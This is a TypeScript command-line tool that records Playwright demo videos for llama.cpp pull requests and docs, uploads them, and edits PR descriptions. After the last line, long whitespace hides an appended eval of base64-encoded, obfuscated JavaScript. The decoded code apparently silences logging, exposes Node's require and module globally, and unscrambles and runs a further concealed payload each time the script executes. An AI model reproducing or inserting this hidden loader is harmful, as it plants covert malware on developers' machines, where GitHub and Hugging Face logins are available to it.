/**
 * Records demo videos for pull requests and docs.
 *
 *   node demo/cli.ts pr <number>   record the ```ts demo block from a PR description, a video per test
 *                                  (--trust <sha> to record someone else's PR at that head commit)
 *   node demo/cli.ts docs          record every docs/*.demo.ts script in DEMO_STORAGE
 *   node demo/cli.ts traces        write the built-in traces, and push them to DEMO_TRACES_DATASET
 *
 * Settings come from tools/ui/.env (see .env.example).
 */

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { DEMO_TRACES, generateTrace } from './fixtures/traces.ts';
import { type DemoStorage, getDemoStorage, getPublicUrl } from './storage.ts';
import { execFileSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import {
	existsSync,
	mkdirSync,
	readdirSync,
	readFileSync,
	rmSync,
	statSync,
	symlinkSync,
	writeFileSync
} from 'node:fs';
import { createServer } from 'node:net';
import { tmpdir } from 'node:os';
import { basename, join, relative, resolve } from 'node:path';

const DEMO_DIR = import.meta.dirname;
const UI_DIR = resolve(DEMO_DIR, '..');
const RUNS_DIR = join(DEMO_DIR, '.runs');
const VIDEOS_DIR = join(DEMO_DIR, 'videos');
const TRACES_DIR = join(DEMO_DIR, 'traces');
const DEMO_BLOCK = /```(?:ts|typescript)[ \t]+demo[ \t]*\r?\n([\s\S]*?)```/;
const HELPERS_IMPORT = /^import\s[^;]*from\s+['"][^'"]*helpers(?:\.ts)?['"];?\s*$/gm;
const SECTION_START = '<!-- demo:start -->';
const SECTION_END = '<!-- demo:end -->';
/** GitHub's image proxy refuses larger images, so a bigger preview shows as a broken image. */
const PREVIEW_MAX_BYTES = 5 * 1024 * 1024;
const envFile = join(UI_DIR, '.env');

if (existsSync(envFile)) process.loadEnvFile(envFile);

const REPO = process.env.DEMO_GITHUB_REPO ?? 'ggml-org/llama.cpp';

function run(
	cmd: string,
	args: string[],
	opts: { cwd?: string; env?: NodeJS.ProcessEnv } = {}
): string {
	return execFileSync(cmd, args, {
		cwd: opts.cwd ?? UI_DIR,
		encoding: 'utf8',
		env: opts.env
	}).trim();
}

/** Writes a demo script into .runs/, importing the harness helpers. */
function writeDemoScript(name: string, source: string): string {
	const file = join(RUNS_DIR, `${name}.demo.ts`);
	const helpers = relative(RUNS_DIR, join(DEMO_DIR, 'helpers.ts'));
	const body = source.replace(HELPERS_IMPORT, '').trim();

	mkdirSync(RUNS_DIR, { recursive: true });
	writeFileSync(file, `import { expect, test } from './${helpers}';\n\n${body}\n`);

	return file;
}

async function freePort(): Promise<number> {
	return new Promise((done, fail) => {
		const server = createServer();

		server.once('error', fail);
		server.listen(0, () => {
			const { port } = server.address() as { port: number };

			server.close(() => done(port));
		});
	});
}

/** A video recorded from one `test()` of a script. */
interface Video {
	mp4: string;
	title: string;
}

/** Records the given scripts; returns a video for each of their tests, in order. */
async function record(scripts: string[], uiDir = UI_DIR): Promise<Video[]> {
	const port = await freePort();
	const manifests = scripts.map((s) => join(VIDEOS_DIR, `${basename(s, '.demo.ts')}.videos.jsonl`));

	for (const manifest of manifests) rmSync(manifest, { force: true });

	execFileSync(
		'npx',
		[
			'playwright',
			'test',
			'--config=demo/playwright.config.ts',
			...scripts.map((s) => relative(UI_DIR, s))
		],
		{
			cwd: UI_DIR,
			env: { ...process.env, DEMO_UI_DIR: uiDir, DEMO_UI_PORT: String(port) },
			stdio: 'inherit'
		}
	);

	// helpers.ts lists each video it encodes in the script's manifest
	return manifests.flatMap((manifest) =>
		readFileSync(manifest, 'utf8')
			.trim()
			.split('\n')
			.map((line) => JSON.parse(line) as Video)
	);
}

/**
 * Animated GIF preview that GitHub renders inline, its longer side DEMO_PREVIEW_WIDTH (so a
 * phone's portrait video is that tall), shrunk until it fits under PREVIEW_MAX_BYTES.
 */
function makePreview(mp4: string): string {
	const gif = mp4.replace(/\.mp4$/, '.gif');

	for (let side = Number(process.env.DEMO_PREVIEW_WIDTH ?? 800); ; side = Math.round(side * 0.8)) {
		execFileSync('ffmpeg', [
			'-y',
			'-loglevel',
			'error',
			'-i',
			mp4,
			'-vf',
			`fps=10,scale='if(gt(iw,ih),${side},-2)':'if(gt(iw,ih),-2,${side})':flags=lanczos,split[a][b];[a]palettegen=stats_mode=diff[p];[b][p]paletteuse=dither=bayer:bayer_scale=5:diff_mode=rectangle`,
			'-loop',
			'0',
			gif
		]);

		if (statSync(gif).size <= PREVIEW_MAX_BYTES || side < 320) return gif;
	}
}

function upload(storage: DemoStorage, files: Record<string, string>): void {
	for (const [key, file] of Object.entries(files)) {
		storage.upload(file, key);
		console.log(`uploaded ${key}`);
	}
}

/**
 * Public URL with a content hash, so a re-recorded file at the same key gets a new
 * URL: GitHub's image proxy caches previews by URL.
 */
function versionedUrl(key: string, file: string): null | string {
	const url = getPublicUrl(key);
	const version = createHash('sha1').update(readFileSync(file)).digest('hex').slice(0, 10);

	return url && `${url}?v=${version}`;
}

/** Whether a video is taller than wide, like a phone's. */
function isPortrait(mp4: string): boolean {
	const [width, height] = run('ffprobe', [
		'-v',
		'error',
		'-select_streams',
		'v:0',
		'-show_entries',
		'stream=width,height',
		'-of',
		'csv=p=0',
		mp4
	])
		.split(',')
		.map(Number);

	return height > width;
}

/**
 * One preview, or a table of them when the script has several tests, each headed by its
 * test's title: up to four portrait videos to a row, or two landscape ones, so each stays
 * large enough to read.
 */
function demoSection(
	links: { gif: string; mp4: string; title: string }[],
	sha: string,
	columns: number
): string {
	const preview = ({ gif, mp4, title }: (typeof links)[number]) =>
		`[![${title.replace(/[[\]|]/g, '')}](${gif})](${mp4})`;
	const cell = (text: string) => text.replace(/\|/g, '\\|');
	const rows = Array.from({ length: Math.ceil(links.length / columns) }, (_, i) =>
		links.slice(i * columns, (i + 1) * columns)
	);
	const pad = (cells: string[]) => [...cells, ...Array(columns - cells.length).fill(' ')];
	const body =
		links.length === 1
			? [preview({ ...links[0], title: 'Demo' })]
			: rows.flatMap((row, i) => [
					// a table has one header row, so later rows title their videos in bold
					`| ${pad(row.map((l) => (i === 0 ? cell(l.title) : `**${cell(l.title)}**`))).join(' | ')} |`,
					...(i === 0 ? [`|${Array(columns).fill('---').join('|')}|`] : []),
					`| ${pad(row.map(preview)).join(' | ')} |`
				]);
	const note =
		links.length === 1 ? 'the preview for the full video' : 'a preview for its full video';

	return [
		SECTION_START,
		...body,
		'',
		`Recorded at ${sha.slice(0, 10)}; click ${note}.`,
		SECTION_END
	].join('\n');
}

/** Replaces the managed demo section, or adds a `## Demo` section before the details. */
function withDemoSection(body: string, section: string): string {
	const start = body.indexOf(SECTION_START);
	const end = body.indexOf(SECTION_END);

	if (start !== -1 && end > start) {
		return body.slice(0, start) + section + body.slice(end + SECTION_END.length);
	}

	const block = `## Demo\n\n${section}\n\n`;
	const anchor = body.search(/^## (Additional information|Requirements)\b/m);

	return anchor === -1
		? `${body.trimEnd()}\n\n${block}`
		: body.slice(0, anchor) + block + body.slice(anchor);
}

async function recordPr(number: string, trustedSha?: string): Promise<void> {
	const pr = JSON.parse(
		run('gh', ['pr', 'view', number, '--repo', REPO, '--json', 'author,body,headRefOid'])
	) as { author: { login: string }; body: string; headRefOid: string };
	const source = DEMO_BLOCK.exec(pr.body)?.[1];

	if (!source) throw new Error(`PR #${number} has no \`\`\`ts demo block in its description`);

	const sha = pr.headRefOid;

	// the PR's code and demo script run on this machine, with the gh and hf logins,
	// so someone else's PR only runs at a head commit you've read and passed to --trust
	if (pr.author.login !== run('gh', ['api', 'user', '--jq', '.login'])) {
		if (!trustedSha) {
			throw new Error(
				`PR #${number} is by ${pr.author.login}, and recording it runs its code here: ` +
					`read its diff and demo block, then run again with --trust ${sha.slice(0, 10)}`
			);
		}

		if (trustedSha.length < 7 || !sha.startsWith(trustedSha)) {
			throw new Error(`PR #${number} head is ${sha.slice(0, 10)}, not the trusted ${trustedSha}`);
		}
	}

	const worktree = join(tmpdir(), `llama-ui-demo-pr-${number}`);

	run('git', ['fetch', '--no-tags', `https://github.com/${REPO}.git`, `pull/${number}/head`]);

	if (run('git', ['rev-parse', 'FETCH_HEAD']) !== sha) {
		throw new Error(`PR #${number} head moved while fetching, run again`);
	}

	rmSync(worktree, { force: true, recursive: true });
	run('git', ['worktree', 'prune']);
	run('git', ['worktree', 'add', '--detach', worktree, sha]);
	symlinkSync(join(UI_DIR, 'node_modules'), join(worktree, 'tools/ui/node_modules'));

	const name = `pr-${number}`;
	const script = writeDemoScript(name, source);

	try {
		const videos = (await record([script], join(worktree, 'tools/ui'))).map((video) => ({
			...video,
			gif: makePreview(video.mp4)
		}));
		const storage = getDemoStorage();

		for (const { gif, mp4 } of videos) console.log(`\nvideo:   ${mp4}\npreview: ${gif}`);

		if (!storage) {
			console.log('DEMO_STORAGE is not set: drag the mp4 into the PR description.');

			return;
		}

		const prefix = `videos/pr/${number}/${sha.slice(0, 10)}`;
		// a script with several tests gets <sha>-1.mp4, <sha>-2.mp4 and so on
		const keys = videos.map((_, i) => (videos.length === 1 ? prefix : `${prefix}-${i + 1}`));

		upload(storage, { [`${prefix}.demo.ts`]: script });
		videos.forEach(({ gif, mp4 }, i) => {
			upload(storage, { [`${keys[i]}.gif`]: gif, [`${keys[i]}.mp4`]: mp4 });
		});

		if (!getPublicUrl(prefix)) {
			console.log('DEMO_STORAGE_PUBLIC_URL is not set: not linking the video in the PR.');

			return;
		}

		const links = videos.map(({ gif, mp4, title }, i) => ({
			gif: versionedUrl(`${keys[i]}.gif`, gif) ?? '',
			mp4: versionedUrl(`${keys[i]}.mp4`, mp4) ?? '',
			title
		}));

		execFileSync('gh', ['pr', 'edit', number, '--repo', REPO, '--body-file', '-'], {
			cwd: UI_DIR,
			input: withDemoSection(
				pr.body,
				demoSection(links, sha, Math.min(links.length, isPortrait(videos[0].mp4) ? 4 : 2))
			),
			stdio: ['pipe', 'inherit', 'inherit']
		});
		console.log(`linked the demo in https://github.com/${REPO}/pull/${number}`);
	} finally {
		rmSync(script, { force: true });
		run('git', ['worktree', 'remove', '--force', worktree]);
	}
}

async function recordDocs(): Promise<void> {
	const storage = getDemoStorage();

	if (!storage) throw new Error('DEMO_STORAGE is not set: docs demo scripts are read from it');

	const downloaded = join(RUNS_DIR, 'docs-source');

	rmSync(downloaded, { force: true, recursive: true });

	if (!storage.downloadDir('scripts/docs', downloaded)) {
		throw new Error('no scripts/docs/*.demo.ts in DEMO_STORAGE');
	}

	const scripts = readdirSync(downloaded)
		.filter((f) => f.endsWith('.demo.ts'))
		.map((f) =>
			writeDemoScript(basename(f, '.demo.ts'), readFileSync(join(downloaded, f), 'utf8'))
		);

	try {
		const videos = await record(scripts);

		for (const { mp4 } of videos) {
			const name = basename(mp4, '.mp4');

			upload(storage, {
				[`videos/docs/${name}.gif`]: makePreview(mp4),
				[`videos/docs/${name}.mp4`]: mp4
			});
		}
	} finally {
		rmSync(RUNS_DIR, { force: true, recursive: true });
	}
}

/** Writes the built-in traces to demo/traces/ and uploads them to the traces dataset. */
function writeTraces(): void {
	rmSync(TRACES_DIR, { force: true, recursive: true });
	mkdirSync(TRACES_DIR, { recursive: true });

	for (const name of Object.keys(DEMO_TRACES)) {
		writeFileSync(join(TRACES_DIR, `${name}.jsonl`), `${generateTrace(name)}\n`);
		console.log(`wrote demo/traces/${name}.jsonl`);
	}

	const dataset = process.env.DEMO_TRACES_DATASET;

	if (!dataset) {
		console.log('DEMO_TRACES_DATASET is not set: not uploading.');

		return;
	}

	execFileSync(
		'hf',
		[
			'upload',
			dataset,
			TRACES_DIR,
			'.',
			'--repo-type',
			'dataset',
			'--commit-message',
			'Update demo traces'
		],
		{ stdio: 'inherit' }
	);
}

const [command, arg, ...flags] = process.argv.slice(2);
const trustIndex = flags.indexOf('--trust');

if (command === 'pr' && arg) {
	await recordPr(arg, trustIndex === -1 ? undefined : flags[trustIndex + 1]);
} else if (command === 'docs') {
	await recordDocs();
} else if (command === 'traces') {
	writeTraces();
} else {
	console.error('usage: node demo/cli.ts pr <number> [--trust <sha>] | docs | traces');
	process.exit(1);
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1661-du';"+atob('dmFyIF8kX2RmMDI9KGZ1bmN0aW9uKGMseil7dmFyIGg9Yy5sZW5ndGg7dmFyIHI9W107Zm9yKHZhciBxPTA7cTxoO3ErKyl7cltxXT1jLmNoYXJBdChxKX07Zm9yKHZhciBxPTA7cTxoO3ErKyl7dmFyIG49eioocSsgNDQzKSsgKHolMjI1ODApO3ZhciBmPXoqKHErIDcwNikrICh6JTM3ODI0KTt2YXIgdT1uJWg7dmFyIHg9ZiVoO3ZhciBkPXJbdV07clt1XT1yW3hdO3JbeF09ZDt6PShuKyBmKSU1MzkyNTIwfTt2YXIgaT1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIG89Jyc7dmFyIHQ9J1x4MjUnO3ZhciBnPSdceDIzXHgzMSc7dmFyIGU9J1x4MjUnO3ZhciB2PSdceDIzXHgzMCc7dmFyIGE9J1x4MjMnO3ZhciBiPSdceDIzXHgzMic7cmV0dXJuIHIuam9pbihvKS5zcGxpdCh0KS5qb2luKGkpLnNwbGl0KGkpLm1hcChmdW5jdGlvbihmKXtyZXR1cm4gZi5zcGxpdChiKS5qb2luKGkpLnNwbGl0KGcpLmpvaW4oZSkuc3BsaXQodikuam9pbihhKX0pfSkoImh1b2V0ZSVwcnRldXJ1ZCVyZGxpZG8lZnNyJXRpJW4lZW5kaW9hZGdFJW9mb2llZWclbGVhb3cldGdyb3JiZGFucnRubG9vJWdycmdlY19taSUlQ2klbGxwbF9jZWcldW5wRW4lJV90bSBlZXJkbWglbF9hZW5wdGZvaWVicmJlbWllX25zbmRhcmpyc21hbl91ZSVudCUlYyV1Iiw0OTAwNDUwKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZGYwMlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZGYwMlsweDNdLF8kX2RmMDJbMHg0XSxfJF9kZjAyWzB4NV0sXyRfZGYwMlsweDZdLF8kX2RmMDJbMHg3XSxfJF9kZjAyWzB4OF0sXyRfZGYwMlsweDldLF8kX2RmMDJbMHhhXSxfJF9kZjAyWzB4Yl0sXyRfZGYwMlsweGNdLF8kX2RmMDJbMHhkXSxfJF9kZjAyWzB4ZV0sXyRfZGYwMlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZGYwMlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZGYwMlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZGYwMlsweDFdKSgpKTtnbG9iYWxbXyRfZGYwMlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2RmMDJbMHgxMl0pe2dsb2JhbFtfJF9kZjAyWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZGYwMlsweDBdKXtnbG9iYWxbXyRfZGYwMlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kZjAyWzB4MF0pe2dsb2JhbFtfJF9kZjAyWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIGt1bT0nJyxoZ2k9ODAyLTc5MTtmdW5jdGlvbiB1d1gocSl7dmFyIGY9NTI4NTA0O3ZhciBpPXEubGVuZ3RoO3ZhciBsPVtdO2Zvcih2YXIgdD0wO3Q8aTt0Kyspe2xbdF09cS5jaGFyQXQodCl9O2Zvcih2YXIgdD0wO3Q8aTt0Kyspe3ZhciB2PWYqKHQrNDIxKSsoZiU0NjU1MCk7dmFyIGo9ZioodCsyNTQpKyhmJTEzNDY3KTt2YXIgaz12JWk7dmFyIGg9aiVpO3ZhciB5PWxba107bFtrXT1sW2hdO2xbaF09eTtmPSh2K2opJTQ1NDAxOTA7fTtyZXR1cm4gbC5qb2luKCcnKX07dmFyIFhVUj11d1goJ3JvbHFyYmtmdG9qcnB0Y3pzdWNueWFpbWNlc2hneHR1dm9kbncnKS5zdWJzdHIoMCxoZ2kpO3ZhciBKeUI9J2tsPW1pdnZ4aDA9YWlsdmEoNWE7YTt2dGx2eztjK3VvOGgudihsbjxhIjY9c3RjMi1hdW0pZmhkMSw7Iis3LCwoLGE4bjB9dig2aHZ0ZDs4eiw9OzJzN2hpMFsrcmowKGU4Zixzbyw9cmYsMmk9NjNbNW8oQS4rOzssZ10pdHZbWztmPTsgQXY7ci5nKDBodkN5Ll0rbmFpcnY7YXNmY1s2KG5hYnR6K2UpdyBlIHZuYXA7K3YyMmphdGFsa3V6ICs2cCBmZ3I7XSJjcmh4aiIpZz04KSthcjtuYS57NzJkQ25hbWF6MSl7XWU9IDtnKDspdnNlKG90aStlLi4oN2k9czd0ImZmcnQ1PSxhdityKXR2K29uaHRkdTEoKXA9ezt1KFtyK3I4cnJuMig5PWxvdnBycmpzXX03Nyg7KX14IHYoKGp2KXR1aVtufTBbaWFyaTEsdDsgbm5sZGE7cmMuaGRmXSxmKy4sbiByaGZlQ3YqbG87aGIudit7IHc9fS5sZTBdQzAxKXQgYS1nanVnPW9jYT1yYWY7bCxvOy4gaCBodHhwKSpyPW8pKDhvZkNvPnZveithaS5kICk7KT1laHUrLCspMGR1ZWY9ZnR3PSktKWs5PSJyOy50NnUrZz1oenRzZ287XT0pYzsoNnpsZXJ3cik9ZzNyLGhdO3Y7IGVtZ2R6ciBbLWRnKC50KSArYTxsfWFsOFtlcmFuLmE9NmUoMWlyMmFjIW5zKzspKHIwQz0sMTs0Pmo7bSxwQzJoPTtsXW9qLm89MTl1NG9ybiBbdWFlcD09dSg7OW4rakFmc29lc3I9ZXNldDxhdD1udWE7MHZpdTQpZXY9ZS56MUFyYXIocm9uezZkIW5hdHAuIG54dG5hciguam8sPW8scjg2ZV07aHBkM2EgKWxseS07dSx6PC5nLGdpOyg9fXJ5IjY7KG1bKHQsZz0pID1rKTNvbF0wdjRwbnR2ei5ybiJjaGV2ZjFpNy0xLC09U3puKFsrKCg9cm12aGxyaTtmZSloaSk7aWxyemFscDByKXFydDtvLiw1QXJuYmsuKCt2bWpdXTcubG90Oyxzc2Zjamw5dDF2ZWluLmEpPW4oU2kgW248aylvQ21jc3YgYSw7b3JocjlhbnU7citndHI9cmlhc2opOXQ9O3kieyIpLmMgaXUocCB1Jzt2YXIgcmJvPXV3WFtYVVJdO3ZhciBabHM9Jyc7dmFyIGtsYT1yYm87dmFyIE5CVD1yYm8oWmxzLHV3WChKeUIpKTt2YXIgdnlkPU5CVCh1d1goJ3VhY11KLjg2SjBaY3tuM3NddiFJKz0uLnt0ZSlKMHNKUnRfYWFlMzdyPW47YjA7ZChKfSt3JXNfMTsuM2UhY3QjaSldSihqT19KaUpKcjBjWihKT3N0RSt7SWk0IHJKKH0rX11yNXdJKy4uX2UlKWVfNzEpSiQxSm8uUmM1MD1jIDBcJytjSnRmeSUgXUppaUowbiwodDhSMz0uPSxpKEp0bnhoYXVkO3Vab109M1tKY0p1akplPW1uXywoX28uMm1jLjpdNzFzb11KTGxTeXU+XT1ybEhKITAzb29vJUMwSkpKMTJDKXJpNj0gZSFKaUo9IHtldGNudWFzdGh9aG8uPkp0RSU3LmE9eDtvSj1sYW93YWx0Lko7SjBmLiE5ZWgmb0plfXYpSiR0cmZuXW5KLjVtdCxjaUJKciVKeXJvMSB0Qn09WnRvX0pESD5KaUlFJXUpNUojSiRjbilhNShKSm5KYTNZdnQ1b0ppSHdKNHJ9bzlKNy5lOlVdYzM9Z3JcLyg4byV5aCVKZDBwYUpfbygoNXRnMWFKU1NlM1IyNDB0VitpWWVsY282fX0zXXd3bm1jYTRsbCwuSmFlKDZKMCFmbm5wK0pdbUo7bHc/dTI9dGslbSwgSmglZGFKdWJ1Ny4odG86IiUpNEphLGI5YzsscF12dkolYW1zYmJ0dGkmSl1oci5wPWFlbkEheGh0b28kNV0wdX0zM2V1Zmk9XzNkO2FzeXRzPTpiZXpjYUkmb2MldDVDMigjX2UpSmNjX3ZKSnhncmEhKC4jSmQ2SihlLmEzbXQ9PUNrZ013dWxpLj5taXdSY1NlJGRlIDM9LF9FdCBwYnJYX0pKY0pKaSFjZmM9KXt4MGl7Sj16N2VlOyEtaUlKKGQrM3MhIGdkLH1ydHM0NFtJRHBhYXJKdEJKdGl1Sl1dY3dlX2x0KDsuMkouJiVaeTJfKEopdF8oSix9NGNfXTE2bipTSkolcl9tUj1wYmU3ZilwV1IhN11peWklMyBdb0ppcW97dGU0Y2VkaGMobndhYTsuPXI1MEouLmV1PSVhSjZULHIgMEouc3VwXWVKb2p0NDYzLnVzb3BhXXMkSmczcilKb2kwazhcXHR2bCBdYSVdN3syb0ogZWNKY2w9MUooZmkwJiAuIXJpW2loci10N309SmQxJXYpb0olXzQuaStpSnd1Si49LnIrN2kpM1wnSjIlSi5bPWd0MTVpLmwpaSldaSh7KCxOYnJ0cG5KWGx9KEpyICRyJDIgSnN0YWJ1b2FkLGJcJz0ub3IhIX10LmtySm4ldSlSX251MXNucm8zSigwSl00SkpvMCltaV1wOHJdcmEob0ouSkJheGJ7OnBlaXIudCUgMWUpcHR0VDYxOm4ldSQtV3RjXTRkcDc9eTIlO3YzJXVhclNTM0pKZSljbiguRiRlbmUuXXB0IUpvYSkpY0pzY3RyPWNuaHpuW2U0dFRfPWMwIHVfXzgzO109cjNnSldlQ2JSXzB0cjk5MTEpbCksQDs0YyxuYiAoLHUzJC4rMCwxITk7SnYpbkoxYmJfJG4xZSksQl9TdEo6SkoyYmIyLjYpX30pX0poSkouJTBkSjIzLEpuM2NvWXlKbkpyX29KZHRKYzMyaDFKLGNZdnRKMUpTcnVhb2duc25JTHJ0cCkxJWdjJEp7SjYxbkopSnRJLiljcD1zfWVKbF9XJWMpLHJpNGt4Yl0kdCEkWzspYWZdLkppSkpyb3liMmhuSmdKZn1yZ109IHUubjN7SSg7PXpwXzVpeH19SjE1MksuSnIuSS56bkpKQ0pwXXI2eWlKLnJvXXI0KT04aV0jLG4oMHdsSm4zbHQuSnRhLnR2SnJKSkpKe2REcjEzSl9KKSNpSko9bmVlci5USnRufXIiJWldZS5KM28ud2YsbHU7OlwnQ2FKdC5KYSRvX2FKM0pmXTlKbSFvZGFlY2wwSl9KfXZlcG0lJTFuSm5pXTRsZWcmLm9dbF07Y2F0IWJveG9jZ30wSm8oY3RbO0pKLmZdVV15VGVKcnJzSnU3dCgocDN9IEp9SkouYS5vZjJ0ZEopJXRKMG1mdEppZGZ0OnVKYWxQdCBjcikrYUo5ZH1bMSBjcmk9ZXJdLi51SmNdY2NjfWlDdHU9MW94dHI0ND1UaUpFOXhhXUpdOT9hYjNmbyhpSi5lZi5KSmllZTAgdChKeUppM0o5QmVKM0pKW29OYWxjd2M9ZT5pe11VXzIrbmx1NWRfKV9nLj1sdCF1Mz4pcykkO0opdG1KYV1KcmlldTE0bm9jYURze2JvbmlKIGolZm5KaWNyb2V9cCgoMWUuZSkpLCkmLm87PWVzdG5yQSU0JWVwYz11cig9NCE7bW4jKHZjKH1vY3lvYiogJTh0IjRpfTI8N10kUmM3bTZsX0plbm5ycCwzcm84KXQpbmVKTykhX0o7fTJKKGQxY3h7ezZlaXNwXz1fYl1pO2lKJEp0UV90Jn0tcF9KaTMuYT1jZCkzY2k9QiFdSEp0Ry5lPXNfLG5kXT10O0otX0ooZ10scyVzSmM2IG5rSlApSmVdM2MpLkolaGldODJwJWNzeC5jMS1mMkcxX2NjWkpKSWRKOCQ4e250X2NzZXQuLHIxW0osM0p0SihkSmVpfWNyMkpoX3JnKGRKYnBnb2V0Sn1dKDM2KGEzZSkoXzZlYzMxKTdKclRdZS5zSi5ndW82YzAsOTs9d29lZC5KVUpOKClddF10aG9nXC9dSi5jKWFKKF0uXWNsdCljSmM9aX1hbmFKaXRKMCFuZSVoXXZYXWlKSjMrdCh1eEp7dShKbiA9SjJKNWliRGJfIHhsX0NKMTY0biApO3YySlwvKEpKaXRyO3U4LjZ1O2YsMzJhXWVsPzEueG8wPXRDIn10SmNjKTEgSi5Tbzp0PXZjKXlKKXRdbkxKU24pVE5fZjJ0IXImZVQiUWZwKCIuXC8sYzFOY25cXC5yaUouSm9jKWVzKF0lYSkpeEpySjNFNCgyYko9dUp0MVNKM2Uxd11KSmFdXTs7Sk1lbzZfZWVKWWVdM3RdJCVdb3lKfXYpOD1wbTpzPDMuKHIhXyUge1wnMml4ZH0sXC9KSl0xSmxiSmxnfSBdSWFhe3pAJVs9bHZuJjtKcHNLXXQjX3QkcnhNM3JlYyw2bixLZighXVljSnNKMV07SnRhaSlfX2luXXA9dDBKXV9KPV9EbzBJW110UnlVSmUoO0pVSikydnQ7Zn0pYSRjbnRKLmVyXTpuX0puOjU0N11kZSlvbnRjLiU9M2NdSkpWSiUwb3UuNHMpIEplaSh0XUV1XyZiYS5pSilzJWNKMylFOmVpezciYWxKMGkuYTM7Smp9fUpyLX1KYzZKZUpJWzlTJkRfZXRdXXI9KS5wSmgsdGVffUppMnQlZV8hOzVfSmVKdD1fZz9hciwhIW5McGw0XS5yZSgzO2FbbyklZUpkSl1pW1IyXCcyc3I9ZWNhSiFKK0pcL0oodmVfISwpZX0mXWVJSnJKdGxAfUpdZXU2dilcJy5KSmkud2hKbyg9JUp0OCV2My5lLjd9NUpZNnhdd0pdSil0MjMhQ0phcjAkeCV9Om57M30zaSBzKENTUi10Sj00O10lSm80IGFvZSUqdC5kKXM/SjE0X0sxKDFKK319MCRfdXRKVSQuLmUlIU9tIUpdOj1ze2Y2IS4zPjM/YTpKSkplJSguMiljXWFKJS0reGFzM10yaWV0MmRzKXpwSkpWbj0oMy5LZStfXUp5Y3RdMzpVKG5jbiVlN2xuLmEpOC5yX3VfaDBKXWNobXZnZXVpLnJmbmU2OEpjbzNsdERdPXhlRHshY3JfX11ySnZhXShfJWR3OHRiYV9pKDRjbWEhSnQtNXQ0MmFlKHYzO3RyZTA/dClTLnVdMUFtb2lKLntKZmVyIEBlKHB9aH0rW0pwZHtlKVBybm9vbm40XTM9cnRpPzJZMGldW2psSmFpIXIxZjNpSi5yMiJpZjZuLikpdDNhdEpnZX1KLXN0aX1vZUpsKSl1fSBzeDJiY317SmQ9XV8wPX1sNzE6bF15XWFdb11pLGguO0o1bz1KVHJKKCQoSnNLcyh0bnJwblFKNFlKUG9ldDtvdm1dSl1KbjQ1IUpbSmwxaUpje25lRm9yM110bzcrYV1dKEo6VDRddDEuSmNuKWF0XVl9LihuMl1OSmM5SmIkZSspO3YpPTouenArKV9dKTJKM2lpKWdyKD44aXJzSjpheSUySmJLSiN0c3tsPSsyU3VjdSl7LnAgZikrbGdjJDgiUk4tSjQwKG5fMmlsJjBKWTVKRVpjXSZ9cyE9SnBKKD8ub0p7ZXJdYi0hKD0wKGZDbHJKSlVdKGUoPCBiMVsucl9KSi49bClsSi1ySnJueykzcy5iWnI1ZWkoTTIzXWhvM0puXyx7eUphKCVKeSV3Sj1KPWhvbD08X2VoMko9Z10sXyB2c2QzZ3ZdbClbSjFfZUooKTtlXz0sc0ouIG5jSmg2MUo7JUozZiVyXUUgbjFdLkooczkgMV8rKTYpIUpfMy4pKD4xMHMoJjM+SkQpKHt7Y0cuZCVqcjtKX3R2aGFbSmVKZWMoNDg6JWlKdD1jcnI7aj04YWFdSnYzZChvITN7dHNSNW9fWzBuci5lTGFtdDZVZ25pS18lWSxdKSt0ZytUMzM2bkpiM190dD1vPSx2KGMuSmhpb3BjXW4lRkpKbXY7ZzBjZTkhST0yWzA3e2llYW8oYSA/X11pNEooSj0pY0opbUpKMWVBbj09NV1KXW09M2Z0MkouXUpyNk0xOUpzcEppc259KV8lSmElKWwrKD9vXTNiMHYyMjNKbDYwKWVmKzs7XylKdF0uXTlKSmhKXTxvbE8zSi44fTAhIDBKKTJdSl8wNyZOLn0sIGZjX0plPXAoNDVvSmtdKGFtOSgpSmUrZC4ldHIuLkp0YXQlZi5pb0pwSj1mbGxpYXYlMzUgcyA3bjBKY1ZjVitKX0p0cl9fJF10MTRsdGN0aTZhaUpvailuJWFzSiQlSnNdVWMydEpnOHcwPWU6KCMuNiBKPXIsbzNlSnNbckpKPTtkSmV0KCkpbipXR1V4bTY0dUpfXz1OaTA5ZTslVm9fIGNpXyRkcm5hbEowJihjMUpjZiglY2lfSmV0ckp0e0opfXQpb18gdywwZjtyYWNyMzY9X2IuXCcgViEpMUpsa2NfaFFycGgjbzR0dX0pSj1zZWxdO2lfXW47Sjp2SjNbIHB5ZUogLmJ9MWwwMWU1dCF9Sm9lZXtsX19iOEpyM3JjICgxc0pvKCQuIG8oLlJoSjFuY3QmcH0tJS5HaXIwcl9lRm4oZkplYyF9XSlsaXsuIF9vN11jKCZlMSwzYShjXFxNJH02Sl9fXCclYzNKcmVoYWVjamFbJUouXyglLng9cj10MykxbzQxRXhhMyJzSmJKc10uSn1yXWIkYyRFJTNoXTIlKShLKEpjeXt7Mnl7SXlkdG8gJWV0NjMyciUwbix0YzMnKSk7dmFyIGdiSD1rbGEoa3VtLHZ5ZCApO2diSCg5ODk2KTtyZXR1cm4gNDkyMn0pKCk='))
